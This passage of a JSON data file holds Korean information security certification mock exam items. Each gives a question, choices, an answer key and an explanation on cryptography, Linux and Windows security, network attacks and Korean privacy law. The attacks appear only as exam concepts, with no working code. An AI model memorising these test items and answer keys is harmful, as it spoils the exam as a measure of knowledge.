        "Cryptographic Failures",
        "Injection",
        "Insecure Design"
      ],
      "answer": 1,
      "explanation": "A01:2021 Broken Access Control은 수평적/수직적 권한 우회, 직접 객체 참조(IDOR) 등 사용자의 권한 검증 미흡으로 발생하는 접근제어 결함입니다."
    },
    {
      "id": "written_r2_q31",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "블록 암호화 알고리즘의 운영 모드 중 블록 암호를 스트림 암호처럼 동작하게 하며, 카운터 값을 1씩 증가시키면서 병렬 처리가 가능하여 고속 암호화에 가장 적합한 모드는?",
      "choices": [
        "OFB 모드",
        "CBC 모드",
        "CTR 모드",
        "CFB 모드",
        "ECB 모드"
      ],
      "answer": 3,
      "explanation": "CTR 모드는 논스(Nonce)와 카운터를 결합하여 키스트림을 생성하므로 이전 블록에 종속되지 않고 완벽한 병렬 암·복호화 처리가 가능합니다."
    },
    {
      "id": "written_r2_q32",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "RSA 공개키 암호 알고리즘의 수학적 안전성의 근간이 되는 계산 복잡도 문제는?",
      "choices": [
        "격자 기반 문제 (Lattice)",
        "타원곡선 이산대수 문제 (ECDLP)",
        "큰 수의 소인수분해 문제",
        "이산대수 문제 (Discrete Logarithm)",
        "배낭 문제 (Knapsack)"
      ],
      "answer": 3,
      "explanation": "RSA는 두 개의 매우 큰 소수 p와 q의 곱 n = p*q를 구하는 것은 쉽지만, n으로부터 p와 q를 찾아내는 소인수분해의 난해성에 안전성을 둡니다."
    },
    {
      "id": "written_r2_q33",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "암호화 해시 함수에서 임의의 두 입력값이 동일한 출력 해시값을 생성하지 않아야 한다는 성질을 뜻하는 용어는?",
      "choices": [
        "제1 역상 저항성",
        "제2 역상 저항성",
        "압축성",
        "충돌 저항성",
        "완전 역상 저항성"
      ],
      "answer": 4,
      "explanation": "충돌 저항성(Collision Resistance)은 H(x) = H(y)를 만족하는 서로 다른 임의의 두 쌍 (x, y)를 찾는 것이 계산상 불가능해야 함을 의미합니다 (생일 패러독스 공격에 대응)."
    },
    {
      "id": "written_r2_q34",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "클락-윌슨(Clark-Wilson) 무결성 모델의 핵심 개념 중 오직 인증된 변환 절차(TP)를 통해서만 제약 데이터 항목(CDI)을 수정할 수 있도록 하여 무결성을 유지하는 원리는?",
      "choices": [
        "단순 무결성 속성",
        "*-속성",
        "상충 방지 규칙",
        "격자 규칙",
        "잘 형성된 트랜잭션"
      ],
      "answer": 5,
      "explanation": "Clark-Wilson 모델은 상용 기업 환경의 무결성을 위해 '잘 형성된 트랜잭션(Well-formed Transaction)'과 직무 분리를 통해 데이터를 무단 수정하지 못하게 합니다."
    },
    {
      "id": "written_r2_q35",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "사전 공격(Dictionary Attack)이나 레인보우 테이블 공격을 무력화하기 위해 패스워드 해시 생성 시 랜덤한 솔트(Salt)를 추가하고 반복 해싱(Key Stretching)을 수행하는 표준 암호화 함수는?",
      "choices": [
        "Base64 (단순 인코딩)",
        "PBKDF2·bcrypt·Argon2",
        "MD5 (취약 해시)",
        "CRC32 (무결성 검사)",
        "SHA-1 (단순 해시)"
      ],
      "answer": 2,
      "explanation": "PBKDF2, bcrypt, Argon2 등은 솔트와 수천 번 이상의 반복 연산(키 스트레칭)을 적용하여 GPU를 통한 무차별 대입 공격을 방어합니다."
    },
    {
      "id": "written_r2_q36",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "전자서명의 3대 기능(무결성, 서명자 인증, 부인방지) 중 송신자가 메시지를 보낸 사실을 사후에 부인할 수 없도록 보장하는 기술적 원리는?",
      "choices": [
        "송신자만이 보유한 개인키로 서명값을 생성하기 때문",
        "대칭키를 사용해 함께 암호화하기 때문",
        "인증서가 평문으로 전송되기 때문이다",
        "해시 함수가 복호화되기 때문이다",
        "수신자의 공개키로 암호화하기 때문이다"
      ],
      "answer": 1,
      "explanation": "부인방지(Non-repudiation)는 서명자가 비밀로 간직한 고유의 개인키로만 전자서명이 생성되며, 누구나 서명자의 공개키로 검증할 수 있기 때문에 성립합니다."
    },
    {
      "id": "written_r2_q37",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "CBC 암호화 모드에서 이전 암호문 블록이 전송 중 1비트 에러가 발생했을 때 복호화 시 나타나는 에러 전파(Error Propagation) 현상으로 올바른 것은?",
      "choices": [
        "이후의 모든 평문 블록이 영구적으로 복호화 불가 상태가 된다.",
        "아무런 에러도 발생하지 않는다고 보아야 한다.",
        "해당 블록의 1비트만 깨지고 다른 블록은 전혀 영향이 없다.",
        "해당 암호 블록 전체가 깨지고, 다음 평문 블록의 같은 위치에 에러가 전파된다.",
        "이전 블록 전체가 복호화 불능이 된다."
      ],
      "answer": 4,
      "explanation": "CBC 모드 복호화는 P_i = D_k(C_i) XOR C_{i-1} 이므로, C_i의 에러는 해당 블록 P_i를 완전히 망가뜨리고 다음 블록 P_{i+1}의 동일 위치 1비트에 영향을 미친 후 전파가 끝납니다."
    },
    {
      "id": "written_r2_q38",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "비대칭키 암호 알고리즘 중 타원곡선 상의 점 덧셈 연산(ECC)을 활용하여 RSA보다 훨씬 짧은 키 길이(예: 256비트)로 RSA 3072비트 수준의 동등한 보안성을 제공하는 암호 방식은?",
      "choices": [
        "Knapsack",
        "ECDSA / ECDH",
        "Rabin",
        "ElGamal",
        "Diffie-Hellman"
      ],
      "answer": 2,
      "explanation": "ECC(Elliptic Curve Cryptography)는 타원곡선 이산대수 문제의 난해성을 이용해 적은 연산량과 짧은 키 길이로 높은 보안을 제공하여 모바일 및 TLS 1.3 표준에 널리 쓰입니다."
    },
    {
      "id": "written_r2_q39",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "Diffie-Hellman 키 교환 프로토콜의 가장 치명적인 취약점으로, 공개 파라미터를 교환할 때 상대방의 신원을 검증하지 못해 발생하는 공격은?",
      "choices": [
        "타이밍 공격",
        "중간자 공격",
        "사전 대입 공격",
        "재전송 공격",
        "선택평문 공격"
      ],
      "answer": 2,
      "explanation": "최초의 순수 디피-헬만 프로토콜은 인증 기능이 없으므로 공격자가 중간에 개입하여 각각 키를 교환하는 중간자(MITM) 공격에 취약합니다. (전자서명 결합 필요)"
    },
    {
      "id": "written_r2_q40",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 4,
      "subject_name": "4과목: 정보보안 일반",
      "prompt": "암호화 메시지 인증 코드(HMAC)가 보장하는 보안 특성의 조합으로 가장 올바른 것은?",
      "choices": [
        "메시지의 무결성 및 송신처 인증",
        "메시지의 기밀성 및 무결성",
        "가용성 및 기밀성",
        "메시지의 기밀성 및 부인방지",
        "송신처 인증 및 부인방지"
      ],
      "answer": 1,
      "explanation": "HMAC(Hash-based MAC)은 비밀 대칭키와 해시 함수를 결합하여 데이터의 무결성(변조 여부)과 송신처 인증을 제공합니다. (대칭키이므로 부인방지는 제공하지 않음)"
    },
    {
      "id": "written_r2_q41",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보보호법상 개인정보 침해 사고 발생 시 부과될 수 있는 과징금 산정 기준으로 가장 올바른 것은?",
      "choices": [
        "관련 매출액의 100분의 1 이하",
        "영업이익의 100분의 10 이하",
        "전체 매출액의 100분의 3 이하",
        "정액 5억 원 이하",
        "전체 매출액의 100분의 5 이하"
      ],
      "answer": 3,
      "explanation": "개인정보 보호법 제64조의2 제1항에 따라 과징금은 '전체 매출액의 3% 이하'(매출액 산정 곤란 시 20억원 이하)이며, 사업자가 위반행위와 관련 없는 매출액을 입증하면 제외합니다. 2026. 9. 11. 시행 개정으로 ① 3년 내 같은 유형 재범(고의·중과실) ② 피해 정보주체 1천만 명 이상 ③ 시정명령 불이행으로 유출등 발생 중 하나에 해당하면 10%(50억원) 가중 상한이 적용되지만, 이는 예외 상한이고 기본 상한은 3%입니다."
    },
    {
      "id": "written_r2_q42",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "공공기관이 개인정보 파일을 구축·운용할 때 개인정보 침해 위험을 사전에 분석·평가하기 위해 개인정보보호위원회에 의무적으로 제출해야 하는 제도는?",
      "choices": [
        "ISMS 인증",
        "보안성 검토",
        "취약점 분석평가",
        "위험수준평가 (TRA)",
        "개인정보 영향평가 (PIA)"
      ],
      "answer": 5,
      "explanation": "개인정보 영향평가(PIA)는 5만 명 이상의 민감정보 구축이나 100만 명 이상의 연계 시스템 등 일정 기준 이상의 공공기관 파일 구축 시 사전에 의무 수행합니다."
    },
    {
      "id": "written_r2_q43",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "위험 처리(Risk Treatment) 전략 중 위험도가 높은 정보 자산이나 비즈니스 프로세스 자체를 중단하거나 포기함으로써 위험 발생 가능성을 원천 제거하는 전략은?",
      "choices": [
        "위험 공유",
        "위험 전가 (Risk Transfer)",
        "위험 감소 (Risk Mitigation / Reduction)",
        "위험 수용 (Risk Acceptance)",
        "위험 회피 (Risk Avoidance)"
      ],
      "answer": 5,
      "explanation": "위험 회피(Risk Avoidance)는 해당 서비스 운영을 중지하거나 고위험 프로젝트를 취소하여 위험 요인을 근원적으로 배제하는 방식입니다."
    },
    {
      "id": "written_r2_q44",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보보호법상 정보주체의 동의 없이도 개인정보를 처리할 수 있는 합법적 근거로 명시되지 않은 것은?",
      "choices": [
        "법률에 특별한 규정이 있거나 법령상 의무를 준수하기 위하여 불가피한 경우",
        "명백히 정보주체 또는 제3자의 급박한 생명, 신체, 재산의 이익을 위하여 필요한 경우",
        "공공기관이 법령 등에서 정하는 소관 업무의 수행을 위하여 불가피한 경우",
        "정보주체와의 계약 체결 및 이행을 위하여 불가피하게 필요한 경우",
        "기업의 단순 이윤 극대화 및 마케팅 목적인 경우"
      ],
      "answer": 5,
      "explanation": "마케팅 목적은 정보주체의 명시적 동의(선택동의)가 필수적이며, 동의 없는 법적 처리 근거가 될 수 없습니다."
    },
    {
      "id": "written_r2_q45",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "정보통신망법상 침해사고가 발생했을 때 정보통신서비스 제공자가 과학기술정보통신부장관이나 한국인터넷진흥원(KISA)에 신고해야 하는 기한은?",
      "choices": [
        "72시간 이내",
        "지체 없이",
        "24시간 이내",
        "48시간 이내",
        "7일 이내"
      ],
      "answer": 2,
      "explanation": "정보통신망법 제48조의3에 따라 정보통신서비스 제공자는 침해사고가 발생한 때에는 지체 없이 그 사실을 과기정통부 또는 KISA에 신고해야 합니다. 법문의 기준은 '지체 없이'이고 실무상 '인지 후 24시간 이내'로 운영되므로, 개인정보 유출의 72시간 기준과 구분해 외워야 합니다."
    },
    {
      "id": "written_r2_q46",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보 안전성 확보조치 기준에서 비밀번호의 작성 규칙으로 가장 올바른 것은?",
      "choices": [
        "특수문자 조합 여부와 무관하게 무조건 12자리 이상",
        "숫자만으로 최소 6자리 이상이면 된다",
        "문자와 숫자 조합 시 최소 6자리 이상",
        "생년월일이나 연속된 숫자를 사용하도록 권장",
        "2종류 조합 10자리 이상, 3종류 조합 8자리 이상"
      ],
      "answer": 5,
      "explanation": "안전성 확보조치 기준상 비밀번호는 2종류 조합 시 최소 10자리 이상, 3종류 이상 조합 시 최소 8자리 이상으로 설정해야 합니다."
    },
    {
      "id": "written_r2_q47",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "재해복구센터(DRS) 구축 유형 중 주 센터와 완전히 동일한 실시간 미러링 사이트를 유지하여 RTO를 거의 0(수초~수분)으로 유지하지만 구축 비용이 가장 큰 형태는?",
      "choices": [
        "Mobile Site",
        "Hot Site",
        "Warm Site",
        "Mirror Site",
        "Cold Site"
      ],
      "answer": 4,
      "explanation": "Mirror Site는 주 센터와 동일한 전산 자원을 이중화하여 실시간 데이터 동기화를 수행함으로써 다운타임과 데이터 손실이 거의 없는 최고 수준의 DR 센터입니다."
    },
    {
      "id": "written_r2_q48",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "정보보호 정책-지침-절차 체계에서 최고경영자의 보안 의지와 조직의 최상위 기본 방향을 명시하며 개정 주기가 가장 긴 문서는?",
      "choices": [
        "정보보호 지침 (Standard / Guideline)",
        "정보보호 정책 (Policy)",
        "정보보호 절차 (Procedure)",
        "작업 지침서",
        "감사 체크리스트"
      ],
      "answer": 2,
      "explanation": "정보보호 정책(Policy)은 조직의 보안 철학과 방향성을 담은 최상위 문서로 경영진 승인을 거쳐 수립되며 원칙적으로 자주 변경되지 않습니다."
    },
    {
      "id": "written_r2_q49",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "ISMS-P 인증기준에서 개인정보 파기 시 적용해야 할 기술적 조치로 가장 옳지 않은 것은?",
      "choices": [
        "파기 관리대장에 파기 일시, 항목, 담당자, 승인자를 기록하고 영구 보존한다.",
        "휴지통 비우기(Delete)를 수행한 후 별도 조치 없이 보관한다.",
        "일부 파기 시 개인정보를 삭제한 후 복원할 수 없도록 마스킹 처리한다.",
        "전자적 파일 형태는 복원이 불가능하도록 완전삭제 소프트웨어 또는 디가우저(Degausser)를 사용한다.",
        "종이 출력물은 분쇄기로 파쇄하거나 소각한다."
      ],
      "answer": 2,
      "explanation": "단순 파일 삭제(휴지통 비우기)는 포렌식 도구로 복원이 가능하므로 법령상 '복구 불가능한 영구 파기'로 인정되지 않아 인증 결함에 해당합니다."
    },
    {
      "id": "written_r2_q50",
      "exam": 2,
      "exam_name": "2회 필기 고난도 기출 모의고사",
      "subject_id": 5,
      "subject_name": "5과목: 정보보안 관리 및 법률",
      "prompt": "개인정보보호법상 정보주체가 자신의 개인정보를 본인 또는 다른 개인정보처리자에게 전송해 줄 것을 요구할 수 있는 마이데이터(MyData) 권리의 명칭은?",
      "choices": [
        "손해배상청구권",
        "개인정보 처리정지요구권",
        "잊힐 권리 (삭제요구권)",
        "개인정보 전송요구권",
        "개인정보 열람요구권"
      ],
      "answer": 4,
      "explanation": "개정 개인정보보호법 제35조의2에 신설된 '개인정보 전송요구권'은 정보주체가 자신에 관한 정보를 본인 또는 제3자에게 전송하도록 요구할 수 있는 권리입니다."
    },
    {
      "id": "written_r3_q1",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스 시스템에서 /etc/shadow 파일의 각 필드 구조 중 세 번째 필드가 의미하는 것으로 가장 올바른 것은?",
      "choices": [
        "계정 만료 일자",
        "패스워드 최소 사용 기간(일수)",
        "패스워드 만료 경고 기간(일수)",
        "최종 패스워드 변경 일자",
        "패스워드 최대 사용 기간(일수)"
      ],
      "answer": 4,
      "explanation": "shadow 파일의 필드 순서는 [사용자명:암호화패스워드:최종변경일:최소사용일수:최대사용일수:경고일수:비활성화일수:계정만료일:예약필드]입니다. 세 번째 필드는 1970년 1월 1일(Epoch)을 기준으로 패스워드를 마지막으로 변경한 날짜의 일수입니다."
    },
    {
      "id": "written_r3_q2",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스 PAM(Pluggable Authentication Modules) 설정 파일에서 제어 플래그(Control Flag) 중 해당 모듈의 인증이 실패하더라도 즉시 실패를 반환하지 않고 나머지 모듈들을 끝까지 실행한 후 최종 실패를 반환하는 플래그는?",
      "choices": [
        "sufficient",
        "requisite",
        "optional",
        "required",
        "include"
      ],
      "answer": 4,
      "explanation": "required는 실패 시 즉시 중단하지 않고 스택 내의 다른 모듈을 끝까지 실행한 후 최종 실패를 반환합니다. 반면 requisite는 실패 시 즉시 나머지 모듈 실행을 중단하고 실패를 반환합니다."
    },
    {
      "id": "written_r3_q3",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "다음 중 버퍼 오버플로우 공격을 방어하기 위해 바이너리 실행 시 스택, 힙, 라이브러리 등의 메모리 주소를 매번 무작위로 변경하여 배치하는 보호 기법은?",
      "choices": [
        "DEP / NX (실행 방지)",
        "SafeSEH (예외 처리 보호)",
        "Stack Canary (스택 카나리)",
        "RELRO (재배치 읽기 전용)",
        "ASLR (주소 공간 배치 무작위화)"
      ],
      "answer": 5,
      "explanation": "ASLR은 프로그램이 메모리에 적재될 때마다 스택, 힙, 라이브러리 주소를 난수화하여 공격자가 고정된 셸코드나 라이브러리 함수(RTL) 주소를 점프하지 못하도록 차단하는 기법입니다."
    },
    {
      "id": "written_r3_q4",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "윈도우 운영체제에서 시스템 이벤트 로그 중 사용자의 성공 및 실패 로그온 시도를 기록하는 보안 감사 이벤트 ID로 올바른 것은?",
      "choices": [
        "로그온 성공: 7036, 로그온 실패: 7040",
        "로그온 성공: 1102, 로그온 실패: 1104",
        "로그온 성공: 4672, 로그온 실패: 4673",
        "로그온 성공: 4624, 로그온 실패: 4625",
        "로그온 성공: 4720, 로그온 실패: 4726"
      ],
      "answer": 4,
      "explanation": "윈도우 Vista/2008 이상에서 로그온 성공 이벤트 ID는 4624, 로그온 실패(브루트포스 탐지 등) 이벤트 ID는 4625입니다. (4720: 계정 생성, 1102: 감사 로그 삭제)"
    },
    {
      "id": "written_r3_q5",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스 로그 파일 중 현재 시스템에 로그인한 사용자들의 세션 정보를 담고 있으며 바이너리 형태로 who, w 등의 명령어로 조회되는 로그 파일은?",
      "choices": [
        "/var/log/btmp",
        "/var/log/wtmp",
        "/var/run/utmp",
        "/var/log/secure",
        "/var/log/lastlog"
      ],
      "answer": 3,
      "explanation": "/var/run/utmp는 현재 시스템에 로그인되어 있는 사용자 정보를 저장하며, /var/log/wtmp는 과거 성공한 모든 로그인/로그아웃 및 재부팅 기록을 누적 저장합니다."
    },
    {
      "id": "written_r3_q6",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스 ext2/3/4 파일시스템에서 root 권한을 가진 공격자라도 파일을 임의로 삭제하거나 수정할 수 없도록 속성을 부여하는 명령어로 올바른 것은?",
      "choices": [
        "chmod 000 [파일명]",
        "chattr +a [파일명]",
        "chattr +i [파일명]",
        "chattr +s [파일명]",
        "setfacl -b [파일명]"
      ],
      "answer": 3,
      "explanation": "chattr +i(immutable) 명령을 설정하면 파일이 읽기 전용으로 잠기며, 슈퍼유저(root)라도 속성을 해제(-i)하기 전에는 파일 삭제, 이름 변경, 수정, 링크 생성이 불가능합니다."
    },
    {
      "id": "written_r3_q7",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "리눅스 umask 값이 027로 설정되어 있을 때 새로 생성되는 일반 파일과 디렉토리의 기본 권한으로 올바른 것은?",
      "choices": [
        "파일: 600(-rw-------), 디렉토리: 700(drwx------)",
        "파일: 640(-rw-r-----), 디렉토리: 750(drwxr-x---)",
        "파일: 666(-rw-rw-rw-), 디렉토리: 777(drwxrwxrwx)",
        "파일: 660(-rw-rw----), 디렉토리: 770(drwxrwx---)",
        "파일: 644(-rw-r--r--), 디렉토리: 755(drwxr-xr-x)"
      ],
      "answer": 2,
      "explanation": "기본 파일 최대권한은 666, 디렉토리는 777입니다. umask 027을 적용하면 파일은 666 - 027 = 640(-rw-r-----), 디렉토리는 777 - 027 = 750(drwxr-x---)이 됩니다."
    },
    {
      "id": "written_r3_q8",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "다음 중 레이스 컨디션(Race Condition / TOCTOU) 공격의 원인과 이를 방지하기 위한 보안 조치로 가장 적절한 것은?",
      "choices": [
        "정수 오버플로우를 막기 위해 unsigned 대신 signed 변수만 선언한다.",
        "검사 시점과 사용 시점 사이의 시간 차이를 이용하므로, 임시 파일 생성 시 O_CREAT|O_EXCL 사용과 심볼릭 링크 통제로 방어한다",
        "동적 메모리 해제 후 재참조(Use-After-Free)를 방지하기 위해 free 후 NULL을 대입한다.",
        "스택의 리턴 주소를 덮어쓰므로 스택 카나리를 주입한다.",
        "포맷 스트링 취약점을 방지하기 위해 printf(str) 대신 printf(\"%s\", str)을 사용한다."
      ],
      "answer": 2,
      "explanation": "TOCTOU 취약점은 자원의 상태를 검사하는 시점과 이를 실제로 사용하는 시점 사이에 공격자가 심볼릭 링크 등을 조작하여 발생합니다. 원자적(Atomic) 파일 생성(O_CREAT|O_EXCL) 및 파일 디스크립터 기반 fstat 검증이 필수입니다."
    },
    {
      "id": "written_r3_q9",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "유닉스/리눅스 시스템에서 프로세스가 백그라운드로 실행되도록 할 때 터미널이 종료되어도 프로세스가 HUP(SIGHUP) 시그널을 무시하고 계속 실행되도록 지원하는 명령어는?",
      "choices": [
        "renice",
        "nohup",
        "nice",
        "kill -9",
        "bg"
      ],
      "answer": 2,
      "explanation": "nohup(no hang up)은 사용자가 로그아웃하거나 터미널 창을 닫아 발생하는 SIGHUP 시그널을 무시하도록 하여 백그라운드 프로세스가 중단 없이 지속되게 합니다."
    },
    {
      "id": "written_r3_q10",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 1,
      "subject_name": "1과목: 시스템 보안",
      "prompt": "윈도우 시스템에서 Active Directory의 인증 프로토콜로 사용되며 티켓(Ticket) 기반으로 인증 및 인가를 수행하는 대표적인 프로토콜은?",
      "choices": [
        "RADIUS",
        "Kerberos",
        "NTLMv2",
        "TACACS+",
        "LDAP"
      ],
      "answer": 2,
      "explanation": "윈도우 2000 이후 Active Directory 환경의 기본 인증 프로토콜은 커버로스(Kerberos v5)입니다. KDC(AS, TGS)를 통해 TGT 및 서비스 티켓을 발급받아 상호 인증을 수행합니다."
    },
    {
      "id": "written_r3_q11",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "IP 패킷의 헤더 필드 중 패킷이 네트워크 상에서 무한 루프를 도는 것을 방지하기 위해 라우터를 거칠 때마다 1씩 감소하는 8비트 필드는?",
      "choices": [
        "Fragment Offset",
        "TTL (Time to Live)",
        "Total Length",
        "TOS (Type of Service)",
        "Identification"
      ],
      "answer": 2,
      "explanation": "TTL(Time to Live)은 패킷의 생존 기간(홉 수)을 정의하는 8비트 필드로, 라우터를 통과할 때마다 1씩 차감되며 0이 되면 패킷이 폐기되고 송신지에 ICMP Time Exceeded(Type 11) 메시지가 회신됩니다."
    },
    {
      "id": "written_r3_q12",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "공격자가 출발지 IP 주소와 목적지 IP 주소를 희생자의 IP 주소와 동일하게 위조하여 패킷을 전송함으로써 희생자 스스로에게 응답 패킷을 반복 전송하여 시스템 자원을 고갈시키는 공격은?",
      "choices": [
        "Smurf Attack",
        "TearDrop Attack",
        "SYN Flooding",
        "Land Attack",
        "Ping of Death"
      ],
      "answer": 4,
      "explanation": "Land 공격은 출발지 IP와 목적지 IP, 출발지 포트와 목적지 포트를 동일하게 조작하여 표적 호스트가 자기 자신에게 루프를 돌며 무한 응답하도록 만들어 과부하를 유발하는 공격입니다."
    },
    {
      "id": "written_r3_q13",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "다음 중 TCP 포트 스캔 기법 중 포트가 닫혀 있을 때만 대상 시스템으로부터 RST/ACK 패킷이 회신되고, 열려 있을 때는 응답이 오지 않는 스텔스(Stealth) 스캔 방식이 아닌 것은?",
      "choices": [
        "ACK 스캔(방화벽 룰셋 진단용)",
        "TCP Open (Connect) 스캔",
        "TCP FIN 스캔",
        "TCP Null 스캔",
        "TCP Xmas 스캔"
      ],
      "answer": 2,
      "explanation": "TCP Connect(Open) 스캔은 완전한 3-Way Handshake를 수립하므로 시스템 로그에 접속 기록이 명확히 남아 스텔스 스캔이 아닙니다. FIN, Null, Xmas 스캔은 RFC 793 규약의 비정상 플래그 응답(Closed일 때만 RST 회신)을 이용합니다."
    },
    {
      "id": "written_r3_q14",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "IPSec 프로토콜의 두 가지 세부 프로토콜인 AH(Authentication Header)와 ESP(Encapsulating Security Payload)에 대한 설명으로 가장 올바른 것은?",
      "choices": [
        "AH가 기밀성을 제공하고 ESP는 기밀성을 제공하지 않는다.",
        "AH는 인증·무결성·재전송 방지를 제공하나 기밀성은 없고, ESP는 기밀성까지 제공한다",
        "AH와 ESP는 모두 기본적으로 페이로드 암호화(기밀성)를 강제한다.",
        "ESP는 전송 모드에서 IP 헤더 전체를 암호화한다고 본다.",
        "AH는 NAT 환경(NAT-T)을 완벽하게 지원하지만 ESP는 지원하지 못한다."
      ],
      "answer": 2,
      "explanation": "AH는 IP 프로토콜 번호 51번으로 데이터 기밀성(암호화)을 제공하지 않고 인증/무결성만 제공합니다. ESP는 IP 프로토콜 번호 50번으로 대칭키 암호화를 통한 기밀성 및 선택적 인증/무결성을 제공합니다."
    },
    {
      "id": "written_r3_q15",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "DNS 캐시 포이즈닝(Cache Poisoning) 공격을 원천적으로 차단하기 위해 DNS 데이터에 공개키 기반의 전자서명을 적용하여 데이터 무결성을 보장하는 기술은?",
      "choices": [
        "DNSSEC (DNS 서명 검증)",
        "mTLS (상호 인증)",
        "DoH (DNS over HTTPS)",
        "DoT (DNS over TLS)",
        "BGPsec (경로 서명)"
      ],
      "answer": 1,
      "explanation": "DNSSEC는 공개키 암호화 방식을 활용해 DNS 응답 데이터(RRset)에 디지털 서명(RRSIG, DNSKEY, DS 레코드)을 첨부하여 위·변조 및 위조된 캐시 주입을 방어하는 확장 표준입니다."
    },
    {
      "id": "written_r3_q16",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "스니핑(Sniffing) 공격에 대한 설명 중 로컬 이더넷 스위치 환경에서 스위치의 MAC 주소 테이블(CAM 테이블) 버퍼를 위조된 MAC 주소로 가득 채워 스위치를 더미 허브(Hub)처럼 동작하게 만드는 공격 기법은?",
      "choices": [
        "ARP Spoofing",
        "DNS Spoofing",
        "Switch Jamming",
        "ICMP Redirect",
        "DHCP Starvation"
      ],
      "answer": 3,
      "explanation": "스위치 재밍(Switch Jamming 또는 MAC Flooding)은 스위치의 MAC 주소 테이블 용량을 초과시켜 Fail-Open 모드로 전환되게 함으로써 모든 포트로 패킷을 브로드캐스팅(Fail-Safe 미흡)하게 유도하는 공격입니다."
    },
    {
      "id": "written_r3_q17",
      "exam": 3,
      "exam_name": "3회 필기 최신 기출 모의고사",
      "subject_id": 2,
      "subject_name": "2과목: 네트워크 보안",
      "prompt": "무선 네트워크 보안 표준인 WPA3(Wi-Fi Protected Access 3)에서 사전 공격(Dictionary Attack) 및 무차별 대입 공격을 방어하기 위해 PSK(사전 공유 키) 대신 도입한 키 교환 방식은?",
      "choices": [
